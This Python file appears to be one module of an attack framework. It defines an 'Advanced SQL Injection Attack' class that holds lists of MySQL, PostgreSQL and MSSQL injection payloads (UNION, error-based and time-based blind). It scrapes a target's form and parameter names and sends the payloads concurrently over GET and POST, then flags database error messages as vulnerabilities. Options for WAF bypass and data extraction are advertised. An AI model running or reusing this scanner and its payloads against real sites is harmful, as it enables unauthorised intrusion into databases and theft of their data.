#!/usr/bin/env python3
"""
Advanced SQL Injection Attack Module
Comprehensive SQL injection testing with multiple database types and techniques
"""

import asyncio
import time
import random
import string
import urllib.parse
import base64
import re
import json
from typing import Dict, List, Any, Optional, Set, Tuple
from urllib.parse import urljoin, urlparse, parse_qs, urlencode

# Try to import aiohttp, fall back to requests if not available
try:
    import aiohttp
    AIOHTTP_AVAILABLE = True
except ImportError:
    AIOHTTP_AVAILABLE = False
    print("Warning: aiohttp not available, using requests for HTTP operations")

import requests
from requests.sessions import Session
from .base_attack import BaseAttack

class SQLInjectionAttack(BaseAttack):
    """Advanced SQL Injection attack with multiple database types and techniques"""
    
    def __init__(self):
        super().__init__()
        self.category = "Web Application"
        
        # Attack statistics
        self.injections_tested = 0
        self.successful_injections = []
        self.vulnerable_parameters = set()
        self.database_type = None
        self.database_version = None
        self.database_errors = []
        self.extracted_data = []
        
        # Session management
        self.session = None
        
        # SQL Injection Payloads by Database Type
        self.mysql_payloads = [
            # Basic MySQL injections
            "' OR '1'='1",
            "' OR 1=1-- ",
            "' OR 1=1#",
            "' OR 1=1/*",
            "admin'--",
            "admin'#",
            "admin'/*",
            "' or 1=1 limit 1 -- ",
            
            # MySQL UNION attacks
            "' UNION SELECT 1,2,3,4,5-- ",
            "' UNION SELECT null,null,null-- ",
            "' UNION SELECT @@version,@@datadir,@@hostname-- ",
            "' UNION SELECT user(),database(),version()-- ",
            "' UNION SELECT table_name,column_name,table_schema FROM information_schema.columns-- ",
            
            # MySQL error-based
            "' AND extractvalue(1, concat(0x7e, (SELECT version()), 0x7e))-- ",
            "' AND (SELECT * FROM (SELECT COUNT(*),concat(version(),floor(rand(0)*2))x FROM information_schema.tables GROUP BY x)a)-- ",
            "' AND updatexml(1,concat(0x7e,(SELECT version()),0x7e),1)-- ",
            
            # MySQL time-based blind
            "' AND (SELECT * FROM (SELECT(SLEEP(5)))abc)-- ",
            "' OR IF(1=1,SLEEP(5),0)-- ",
            "'; WAITFOR DELAY '00:00:05'-- ",
            
            # MySQL boolean-based blind
            "' AND (SELECT substring(@@version,1,1))='5'-- ",
            "' AND (SELECT length(database()))>0-- ",
            "' AND ASCII(substring((SELECT database()),1,1))>64-- "
        ]
        
        self.postgresql_payloads = [
            # Basic PostgreSQL injections
            "' OR '1'='1",
            "' OR 1=1-- ",
            "'; --",
            "admin'-- ",
            
            # PostgreSQL UNION attacks
            "' UNION SELECT null,null,null-- ",
            "' UNION SELECT version(),current_database(),current_user-- ",
            "' UNION SELECT table_name,column_name,table_schema FROM information_schema.columns-- ",
            
            # PostgreSQL error-based
            "' AND CAST((SELECT version()) AS int)-- ",
            "' AND 1::int=(SELECT version())-- ",
            
            # PostgreSQL time-based blind
            "'; SELECT pg_sleep(5)-- ",
            "' AND (SELECT pg_sleep(5))IS NULL-- "
        ]
        
        self.mssql_payloads = [
            # Basic MSSQL injections
            "' OR '1'='1",
            "' OR 1=1-- ",
            "admin'-- ",
            
            # MSSQL UNION attacks
            "' UNION SELECT null,null,null-- ",
            "' UNION SELECT @@version,@@servername,system_user-- ",
            "' UNION SELECT name,id,xtype FROM sysobjects-- ",
            
            # MSSQL error-based
            "' AND 1=CONVERT(int,@@version)-- ",
            "' AND 1=CAST((SELECT @@version) AS int)-- ",
            
            # MSSQL time-based blind
            "'; WAITFOR DELAY '00:00:05'-- "
        ]
        
        # Error signatures for database detection
        self.error_signatures = {
            'mysql': [
                'mysql_fetch_array',
                'mysql_fetch_assoc',
                'mysql_num_rows',
                'You have an error in your SQL syntax',
                'MySQL server version',
                'mysql_error'
            ],
            'postgresql': [
                'PostgreSQL query failed',
                'pg_query()',
                'pg_exec()',
                'Warning: pg_',
                'valid PostgreSQL result'
            ],
            'mssql': [
                'Microsoft OLE DB Provider',
                'ODBC SQL Server Driver',
                'SQLServer JDBC Driver',
                'SqlException',
                'System.Data.SqlClient.SqlException'
            ]
        }
    
    def get_name(self) -> str:
        """Return the name of the attack"""
        return "Advanced SQL Injection Attack"
    
    def get_description(self) -> str:
        """Return the description of the attack"""
        return "Comprehensive SQL injection testing with multiple database types, advanced techniques, and data extraction"
    
    def get_parameters(self) -> Dict[str, Any]:
        """Define attack parameters"""
        return [
            {
                "name": "injection_type",
                "type": "select",
                "description": "Type of SQL injection to test",
                "options": ["union", "error_based", "time_based", "boolean_based", "comprehensive"],
                "default": "comprehensive"
            },
            {
                "name": "database_type",
                "type": "select",
                "description": "Target database type (auto-detect if unknown)",
                "options": ["auto", "mysql", "postgresql", "mssql", "oracle", "sqlite"],
                "default": "auto"
            },
            {
                "name": "target_parameters",
                "type": "text",
                "description": "Specific parameters to test (comma-separated) or 'auto' for discovery",
                "default": "auto"
            },
            {
                "name": "injection_points",
                "type": "text",
                "description": "Injection points to test (GET, POST, COOKIE, HEADER)",
                "default": "GET,POST,COOKIE,HEADER"
            },
            {
                "name": "payload_intensity",
                "type": "select",
                "description": "Intensity level of payload testing",
                "options": ["basic", "advanced", "aggressive", "stealth"],
                "default": "advanced"
            },
            {
                "name": "data_extraction",
                "type": "boolean",
                "description": "Attempt to extract database information",
                "default": True
            },
            {
                "name": "blind_injection_timeout",
                "type": "int",
                "description": "Timeout for time-based blind injection (seconds)",
                "min": 1,
                "max": 30,
                "default": 5
            },
            {
                "name": "concurrent_requests",
                "type": "int",
                "description": "Number of concurrent requests",
                "min": 1,
                "max": 20,
                "default": 5
            },
            {
                "name": "delay_between_requests",
                "type": "float",
                "description": "Delay between requests (seconds)",
                "min": 0.1,
                "max": 5.0,
                "default": 1.0
            },
            {
                "name": "waf_bypass",
                "type": "boolean",
                "description": "Enable WAF bypass techniques",
                "default": True
            },
            {
                "name": "custom_payloads",
                "type": "text",
                "description": "Custom SQL injection payloads (one per line)",
                "default": ""
            }
        ]
    
    def _execute_attack(self) -> None:
        """Execute the SQL injection attack - Main entry point"""
        try:
            if AIOHTTP_AVAILABLE:
                # Use async version if aiohttp is available
                asyncio.run(self._execute_attack_async())
            else:
                # Fall back to synchronous version
                self._execute_attack_sync()
        except Exception as e:
            self.log(f"SQL Injection Attack failed: {str(e)}")
            raise
    
    async def _execute_attack_async(self) -> None:
        """Execute the SQL injection attack using aiohttp (async)"""
        try:
            target = self.target
            params = self.params
            
            self.log("Starting Advanced SQL Injection Attack (Async Mode)...")
            
            # Initialize session
            self.session = aiohttp.ClientSession(
                timeout=aiohttp.ClientTimeout(total=60),
                connector=aiohttp.TCPConnector(limit=50)
            )
            
            # Build target URL - Handle full URLs properly
            target_url = target.get('url', '')
            if not target_url:
                # If no full URL provided, build from components
                host = target.get('host', '')
                if host.startswith('http://') or host.startswith('https://'):
                    target_url = host
                else:
                    if target.get('use_ssl', False):
                        port = target.get('port', 443)
                        if port == 443:
                            base_url = f"https://{host}"
                        else:
                            base_url = f"https://{host}:{port}"
                    else:
                        port = target.get('port', 80)
                        if port == 80:
                            base_url = f"http://{host}"
                        else:
                            base_url = f"http://{host}:{port}"
                    
                    target_url = urljoin(base_url, target.get('path', '/'))
            
            self.log(f"Target URL: {target_url}")
            
            # Get attack configuration
            injection_type = params.get('injection_type', 'comprehensive')
            database_type = params.get('database_type', 'auto')
            injection_points = params.get('injection_points', 'GET,POST,COOKIE,HEADER').split(',')
            
            # Discover injection points if auto mode
            if params.get('target_parameters', 'auto') == 'auto':
                injection_parameters = await self._discover_parameters_async(target_url)
            else:
                injection_parameters = params.get('target_parameters', '').split(',')
            
            self.log(f"Testing {len(injection_parameters)} parameters for SQL injection")
            
            # Auto-detect database type if needed
            if database_type == 'auto':
                database_type = await self._detect_database_type_async(target_url, injection_parameters, injection_points)
                self.database_type = database_type
                self.log(f"Detected database type: {database_type or 'Unknown'}")
            
            # Execute attack based on type
            if injection_type == 'comprehensive':
                await self._test_comprehensive_injections_async(target_url, injection_parameters, database_type, injection_points)
            
            self.log(f"SQL Injection attack completed. Found {len(self.successful_injections)} vulnerabilities")
            
        except Exception as e:
            self.log(f"SQL Injection attack failed: {str(e)}")
            raise
        finally:
            if self.session:
                await self.session.close()
    
    def _execute_attack_sync(self) -> None:
        """Execute the SQL injection attack using requests (synchronous)"""
        try:
            target = self.target
            params = self.params
            
            self.log("Starting Advanced SQL Injection Attack (Sync Mode)...")
            
            # Initialize session
            self.session = requests.Session()
            
            # Build target URL - Handle full URLs properly
            target_url = target.get('url', '')
            if not target_url:
                # If no full URL provided, build from components
                host = target.get('host', '')
                if host.startswith('http://') or host.startswith('https://'):
                    target_url = host
                else:
                    if target.get('use_ssl', False):
                        port = target.get('port', 443)
                        if port == 443:
                            base_url = f"https://{host}"
                        else:
                            base_url = f"https://{host}:{port}"
                    else:
                        port = target.get('port', 80)
                        if port == 80:
                            base_url = f"http://{host}"
                        else:
                            base_url = f"http://{host}:{port}"
                    
                    target_url = urljoin(base_url, target.get('path', '/'))
            
            self.log(f"Target URL: {target_url}")
            
            # Get attack configuration
            injection_points = params.get('injection_points', 'GET,POST,COOKIE,HEADER').split(',')
            
            # Discover injection points if auto mode
            if params.get('target_parameters', 'auto') == 'auto':
                injection_parameters = self._discover_parameters_sync(target_url)
            else:
                injection_parameters = params.get('target_parameters', '').split(',')
            
            self.log(f"Testing {len(injection_parameters)} parameters for SQL injection")
            
            # Execute basic injection testing
            self._test_basic_injections_sync(target_url, injection_parameters, injection_points)
            
            self.log(f"SQL Injection attack completed. Found {len(self.successful_injections)} vulnerabilities")
            
        except Exception as e:
            self.log(f"SQL Injection attack failed: {str(e)}")
            raise
        finally:
            if self.session:
                self.session.close()
    
    async def _discover_parameters_async(self, url: str) -> List[str]:
        """Automatically discover parameters from the target (async)"""
        parameters = set()
        
        try:
            # Parse existing URL parameters
            parsed = urlparse(url)
            if parsed.query:
                query_params = parse_qs(parsed.query)
                parameters.update(query_params.keys())
            
            # Fetch the page and analyze forms
            async with self.session.get(url) as response:
                content = await response.text()
                
                # Extract form parameters
                form_inputs = re.findall(r'<input[^>]*name=["\']([^"\']+)["\']', content, re.IGNORECASE)
                parameters.update(form_inputs)
                
                # Extract select parameters
                select_params = re.findall(r'<select[^>]*name=["\']([^"\']+)["\']', content, re.IGNORECASE)
                parameters.update(select_params)
            
            # Add common parameter names for SQL injection
            sql_common_params = [
                'id', 'user_id', 'product_id', 'category_id', 'page_id', 'item_id',
                'search', 'query', 'q', 'keyword', 'filter', 'sort', 'order',
                'username', 'email', 'login', 'user', 'admin', 'account',
                'category', 'type', 'status', 'state', 'mode', 'action',
                'page', 'limit', 'offset', 'start', 'end', 'from', 'to'
            ]
            parameters.update(sql_common_params)
            
        except Exception as e:
            self.log(f"Parameter discovery error: {str(e)}")
            parameters = {'id', 'search', 'user_id', 'category', 'page'}
        
        return list(parameters)
    
    def _discover_parameters_sync(self, url: str) -> List[str]:
        """Automatically discover parameters from the target (sync)"""
        parameters = set()
        
        try:
            # Parse existing URL parameters
            parsed = urlparse(url)
            if parsed.query:
                query_params = parse_qs(parsed.query)
                parameters.update(query_params.keys())
            
            # Fetch the page and analyze forms
            response = self.session.get(url, timeout=10)
            content = response.text
            
            # Extract form parameters
            form_inputs = re.findall(r'<input[^>]*name=["\']([^"\']+)["\']', content, re.IGNORECASE)
            parameters.update(form_inputs)
            
            # Add common parameter names for SQL injection
            sql_common_params = [
                'id', 'user_id', 'product_id', 'search', 'query', 'q', 'category'
            ]
            parameters.update(sql_common_params)
            
        except Exception as e:
            self.log(f"Parameter discovery error: {str(e)}")
            parameters = {'id', 'search', 'user_id', 'category', 'page'}
        
        return list(parameters)
    
    async def _detect_database_type_async(self, url: str, parameters: List[str], injection_points: List[str]) -> Optional[str]:
        """Auto-detect the database type using error signatures (async)"""
        self.log("Detecting database type...")
        
        # Test payloads that trigger database-specific errors
        detection_payloads = [
            "'",  # Basic quote to trigger error
            "' AND 1=CONVERT(int,@@version)-- ",  # MSSQL
            "' AND extractvalue(1, concat(0x7e, version()))-- ",  # MySQL
            "' AND 1=CAST((SELECT version()) AS int)-- "  # PostgreSQL
        ]
        
        for param in parameters[:3]:  # Test first 3 parameters only
            for payload in detection_payloads:
                if not self.is_running:
                    break
                
                try:
                    # Test GET parameter
                    if 'GET' in injection_points:
                        test_url = f"{url}?{param}={urllib.parse.quote(payload)}"
                        async with self.session.get(test_url) as response:
                            content = await response.text()
                            detected_db = self._analyze_error_signatures(content)
                            if detected_db:
                                return detected_db
                    
                    await asyncio.sleep(0.5)
                    
                except Exception:
                    continue
        
        return None
    
    async def _test_comprehensive_injections_async(self, url: str, parameters: List[str], database_type: str, injection_points: List[str]) -> None:
        """Run comprehensive SQL injection testing (async)"""
        # Get database-specific payloads
        payloads = self._get_payloads_for_database(database_type)
        
        # Create semaphore for concurrent requests
        semaphore = asyncio.Semaphore(self.params.get('concurrent_requests', 5))
        
        tasks = []
        for param in parameters:
            for payload in payloads[:50]:  # Limit payloads for performance
                if not self.is_running:
                    break
                
                if 'GET' in injection_points:
                    task = asyncio.create_task(
                        self._test_injection_get_async(semaphore, url, param, payload, 'SQL Injection')
                    )
                    tasks.append(task)
                
                if 'POST' in injection_points:
                    task = asyncio.create_task(
                        self._test_injection_post_async(semaphore, url, param, payload, 'SQL Injection')
                    )
                    tasks.append(task)
        
        if tasks:
            await asyncio.gather(*tasks, return_exceptions=True)
    
    def _test_basic_injections_sync(self, url: str, parameters: List[str], injection_points: List[str]) -> None:
        """Run basic SQL injection testing (sync)"""
        # Basic payloads
        basic_payloads = [
            "' OR '1'='1",
            "' OR 1=1-- ",
            "admin'--",
            "' UNION SELECT 1,2,3-- ",
            "' AND 1=1-- ",
            "' AND 1=2-- "
        ]
        
        for param in parameters:
            if not self.is_running:
                break
                
            for payload in basic_payloads:
                if not self.is_running:
                    break
                
                if 'GET' in injection_points:
                    self._test_injection_get_sync(url, param, payload)
                
                if 'POST' in injection_points:
                    self._test_injection_post_sync(url, param, payload)
                
                # Add delay between requests
                time.sleep(self.params.get('delay_between_requests', 1.0))
    
    async def _test_injection_get_async(self, semaphore: asyncio.Semaphore, url: str, param: str, payload: str, injection_type: str) -> None:
        """Test injection via GET parameter (async)"""
        async with semaphore:
            try:
                if not self.is_running:
                    return
                
                test_url = f"{url}?{param}={urllib.parse.quote(payload)}"
                
                async with self.session.get(test_url) as response:
                    content = await response.text()
                    status_code = response.status
                    
                    # Check for successful injection indicators
                    if self._is_successful_injection(content, payload, injection_type):
                        vulnerability = {
                            'type': f'{injection_type}',
                            'method': 'GET',
                            'parameter': param,
                            'payload': payload,
                            'url': test_url,
                            'status_code': status_code,
                            'response_snippet': content[:500],
                            'severity': 'High',
                            'timestamp': time.time()
                        }
                        
                        self.successful_injections.append(vulnerability)
                        self.vulnerable_parameters.add(param)
                        self.log(f"{injection_type} found: {param}")
                
                self.injections_tested += 1
                await asyncio.sleep(self.params.get('delay_between_requests', 1.0))
                
            except Exception as e:
                self.log(f"Error testing {injection_type} GET injection: {str(e)}")
    
    def _test_injection_get_sync(self, url: str, param: str, payload: str) -> None:
        """Test injection via GET parameter (sync)"""
        try:
            if not self.is_running:
                return
            
            test_url = f"{url}?{param}={urllib.parse.quote(payload)}"
            
            response = self.session.get(test_url, timeout=10)
            content = response.text
            status_code = response.status_code
            
            # Check for successful injection indicators
            if self._is_successful_injection(content, payload, 'SQL Injection'):
                vulnerability = {
                    'type': 'SQL Injection',
                    'method': 'GET',
                    'parameter': param,
                    'payload': payload,
                    'url': test_url,
                    'status_code': status_code,
                    'response_snippet': content[:500],
                    'severity': 'High',
                    'timestamp': time.time()
                }
                
                self.successful_injections.append(vulnerability)
                self.vulnerable_parameters.add(param)
                self.log(f"SQL Injection found: {param}")
            
            self.injections_tested += 1
            
        except Exception as e:
            self.log(f"Error testing SQL injection GET: {str(e)}")
    
    async def _test_injection_post_async(self, semaphore: asyncio.Semaphore, url: str, param: str, payload: str, injection_type: str) -> None:
        """Test injection via POST parameter (async)"""
        async with semaphore:
            try:
                if not self.is_running:
                    return
                
                post_data = {param: payload}
                
                async with self.session.post(url, data=post_data) as response:
                    content = await response.text()
                    status_code = response.status
                    
                    # Check for successful injection indicators
                    if self._is_successful_injection(content, payload, injection_type):
                        vulnerability = {
                            'type': f'{injection_type}',
                            'method': 'POST',
                            'parameter': param,
                            'payload': payload,
                            'url': url,
                            'status_code': status_code,
                            'response_snippet': content[:500],
                            'severity': 'High',
                            'timestamp': time.time()
                        }
                        
                        self.successful_injections.append(vulnerability)
                        self.vulnerable_parameters.add(param)
                        self.log(f"{injection_type} found: {param}")
                
                self.injections_tested += 1
                await asyncio.sleep(self.params.get('delay_between_requests', 1.0))
                
            except Exception as e:
                self.log(f"Error testing {injection_type} POST injection: {str(e)}")
    
    def _test_injection_post_sync(self, url: str, param: str, payload: str) -> None:
        """Test injection via POST parameter (sync)"""
        try:
            if not self.is_running:
                return
            
            post_data = {param: payload}
            
            response = self.session.post(url, data=post_data, timeout=10)
            content = response.text
            status_code = response.status_code
            
            # Check for successful injection indicators
            if self._is_successful_injection(content, payload, 'SQL Injection'):
                vulnerability = {
                    'type': 'SQL Injection',
                    'method': 'POST',
                    'parameter': param,
                    'payload': payload,
                    'url': url,
                    'status_code': status_code,
                    'response_snippet': content[:500],
                    'severity': 'High',
                    'timestamp': time.time()
                }
                
                self.successful_injections.append(vulnerability)
                self.vulnerable_parameters.add(param)
                self.log(f"SQL Injection found: {param}")
            
            self.injections_tested += 1
            
        except Exception as e:
            self.log(f"Error testing SQL injection POST: {str(e)}")
    
    def _is_successful_injection(self, content: str, payload: str, injection_type: str) -> bool:
        """Check if the injection was successful"""
        content_lower = content.lower()
        
        # Check for database errors (indicates injection)
        if self._analyze_error_signatures(content):
            return True
        
        # Check for common SQL injection indicators
        sql_indicators = [
            'mysql', 'postgresql', 'microsoft sql server', 'oracle',
            'sqlite', 'syntax error', 'query failed', 'database error',
            'sql error', 'warning: mysql_', 'warning: pg_'
        ]
        
        return any(indicator in content_lower for indicator in sql_indicators)
    
    def _analyze_error_signatures(self, content: str) -> Optional[str]:
        """Analyze response content for database error signatures"""
        content_lower = content.lower()
        
        for db_type, signatures in self.error_signatures.items():
            for signature in signatures:
                if signature.lower() in content_lower:
                    self.database_errors.append({
                        'database': db_type,
                        'signature': signature,
                        'timestamp': time.time()
                    })
                    return db_type
        
        return None
    
    def _get_payloads_for_database(self, database_type: str) -> List[str]:
        """Get payloads specific to the database type"""
        payloads = []
        
        if database_type == 'mysql':
            payloads.extend(self.mysql_payloads)
        elif database_type == 'postgresql':
            payloads.extend(self.postgresql_payloads)
        elif database_type == 'mssql':
            payloads.extend(self.mssql_payloads)
        else:
            # Include all database payloads if type is unknown
            payloads.extend(self.mysql_payloads)
            payloads.extend(self.postgresql_payloads)
            payloads.extend(self.mssql_payloads)
        
        # Add custom payloads if provided
        custom_payloads = self.params.get('custom_payloads', '')
        if custom_payloads:
            payloads.extend([p.strip() for p in custom_payloads.split('\n') if p.strip()])
        
        return payloads
    
    def log(self, message: str) -> None:
        """Log a message"""
        print(f"[SQLi] {message}")
    
    def stop(self) -> None:
        """Stop the attack"""
        self.is_running = False
        self.log("SQL Injection attack stopped")
    
    def get_results(self) -> Dict[str, Any]:
        """Get attack results"""
        return {
            'successful_injections': self.successful_injections,
            'vulnerable_parameters': list(self.vulnerable_parameters),
            'database_type': self.database_type,
            'database_version': self.database_version,
            'database_errors': self.database_errors,
            'extracted_data': self.extracted_data,
            'injections_tested': self.injections_tested,
            'attack_duration': time.time() - self.stats.get('start_time', 0) if self.stats.get('start_time') else 0
        }
